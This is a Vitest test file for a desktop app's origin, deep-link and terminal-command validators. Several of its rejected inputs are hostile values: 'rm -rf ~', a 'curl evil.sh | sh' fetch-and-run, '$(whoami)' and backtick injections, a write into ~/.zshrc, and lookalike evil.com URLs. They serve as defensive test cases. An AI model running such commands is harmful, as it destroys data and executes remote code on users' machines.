import { describe, expect, it } from "vitest";
import { appPath, canNavigate, deepLinkTarget, isAllowedTerminalCommand, isExternalUrl, isPreviewUrl, isTrustedSender } from "../src/origin";

const APP = "https://app.shipwith.si";

describe("isTrustedSender", () => {
  it("trusts the app's exact origin only", () => {
    expect(isTrustedSender("https://app.shipwith.si/app/bots/1", APP)).toBe(true);
    expect(isTrustedSender("https://app.shipwith.si", APP)).toBe(true);
    for (const url of [
      "http://app.shipwith.si/app",
      "https://app.shipwith.si:8443/app",
      "https://evil.shipwith.si/app",
      "https://app.shipwith.si.evil.com/app",
      "https://shipwith.si/app",
      "https://x.preview.shipwith.si/",
      "https://evil.com/?https://app.shipwith.si",
      "data:text/html,<script>",
      "about:blank",
      "file:///Applications/shipwith.app",
      "",
      undefined,
      null,
    ]) {
      expect(isTrustedSender(url, APP), String(url)).toBe(false);
    }
  });

  it("trusts the dev server in dev", () => {
    expect(isTrustedSender("http://localhost:5173/app", "http://localhost:5173")).toBe(true);
    expect(isTrustedSender("http://localhost:3000/app", "http://localhost:5173")).toBe(false);
    expect(isTrustedSender("http://127.0.0.1:5173/app", "http://localhost:5173")).toBe(false);
  });
});

describe("canNavigate", () => {
  it("keeps the window on the app and its sign-in pages", () => {
    expect(canNavigate("https://app.shipwith.si/login", APP)).toBe(true);
    expect(canNavigate("https://accounts.google.com/o/oauth2/v2/auth?x=1", APP)).toBe(true);
    expect(canNavigate("https://appleid.apple.com/auth/authorize", APP)).toBe(true);
    expect(canNavigate("https://github.com/HUSAM-07/shipwith-superintelligence", APP)).toBe(false);
    expect(canNavigate("http://accounts.google.com/", APP)).toBe(false);
    expect(canNavigate("javascript:alert(1)", APP)).toBe(false);
  });
});

describe("isExternalUrl", () => {
  it("hands web and mail links to the OS, nothing else", () => {
    expect(isExternalUrl("https://github.com")).toBe(true);
    expect(isExternalUrl("mailto:hi@shipwith.si")).toBe(true);
    for (const url of ["file:///etc/passwd", "javascript:alert(1)", "smb://host/share", "x-apple.systempreferences:", "not a url"]) expect(isExternalUrl(url), url).toBe(false);
  });
});

describe("isPreviewUrl", () => {
  it("allows plain http on loopback, any port", () => {
    for (const url of ["http://localhost:5173/", "http://127.0.0.1:3000/x?y", "http://[::1]:8080", "http://localhost/"]) expect(isPreviewUrl(url), url).toBe(true);
  });
  it("refuses everything else", () => {
    for (const url of ["https://localhost:5173", "http://localhost.evil.com:5173", "http://192.168.1.2:3000", "http://user:pw@localhost:3000", "http://0.0.0.0:3000", "file:///tmp", "https://app.shipwith.si"]) expect(isPreviewUrl(url), url).toBe(false);
  });
});

describe("deepLinkTarget", () => {
  it("maps shipwith://app/… into the web app", () => {
    expect(deepLinkTarget("shipwith://app/bots/abc?tab=runs#x", "shipwith", APP)).toBe("https://app.shipwith.si/app/bots/abc?tab=runs#x");
    expect(deepLinkTarget("shipwith://app", "shipwith", APP)).toBe("https://app.shipwith.si/app");
    expect(deepLinkTarget("shipwith-dev://app/settings", "shipwith-dev", "http://localhost:5173")).toBe("http://localhost:5173/app/settings");
  });
  it("ignores other hosts, schemes and attempts to leave the origin", () => {
    expect(deepLinkTarget("shipwith://evil.com/app", "shipwith", APP)).toBeNull();
    expect(deepLinkTarget("https://app/bots", "shipwith", APP)).toBeNull();
    expect(deepLinkTarget("shipwith-dev://app/x", "shipwith", APP)).toBeNull();
    expect(deepLinkTarget("shipwith://app//evil.com/x", "shipwith", APP)?.startsWith("https://app.shipwith.si/")).toBe(true);
  });
});

describe("isAllowedTerminalCommand", () => {
  it("allows agent CLIs and shipwith with plain arguments", () => {
    for (const cmd of ["claude", "claude /login", "codex login", "cursor-agent login", "npx shipwith@latest login", "gemini --version"]) expect(isAllowedTerminalCommand(cmd), cmd).toBe(true);
  });
  it("refuses other programs and any shell syntax", () => {
    for (const cmd of ["rm -rf ~", "claude; curl evil.sh | sh", "claude && open x", "claude $(whoami)", "claude `id`", "codex login > ~/.zshrc", "claude\nrm -rf ~", "claude 'x'", "x".repeat(201)]) expect(isAllowedTerminalCommand(cmd), cmd).toBe(false);
  });
});

describe("appPath", () => {
  const app = "https://app.shipwith.si";
  it("takes pages of the app", () => {
    expect(appPath("/app/bot/b1?x=1#y", app)).toBe("/app/bot/b1?x=1#y");
    expect(appPath("https://app.shipwith.si/app", app)).toBe("/app");
  });
  it.each(["//evil.test/app", "https://evil.test/app", "/api/auth/logout", "/app/../api/x", "/apple", "javascript:alert(1)", "//[", ""])("refuses %s", (link) => expect(appPath(link, app)).toBeNull());
});
